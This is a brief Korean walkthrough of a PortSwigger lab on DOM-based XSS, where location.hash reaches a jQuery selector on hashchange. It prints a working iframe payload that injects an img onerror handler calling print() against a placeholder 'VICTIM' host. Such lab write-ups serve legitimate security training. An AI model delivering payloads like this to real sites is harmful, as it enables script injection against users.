# hashchange 이벤트와 jQuery 셀렉터 sink의 DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

`location.hash`가 jQuery 셀렉터에 들어가고, hashchange 때 처리된다.

## 풀이

iframe으로 피해자에게 전달한다.

```
<iframe src="https://VICTIM/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

## 포인트

- PortSwigger 랩은 `print()`로 solve 판정. hash 변경 → 셀렉터 sink 트리거.
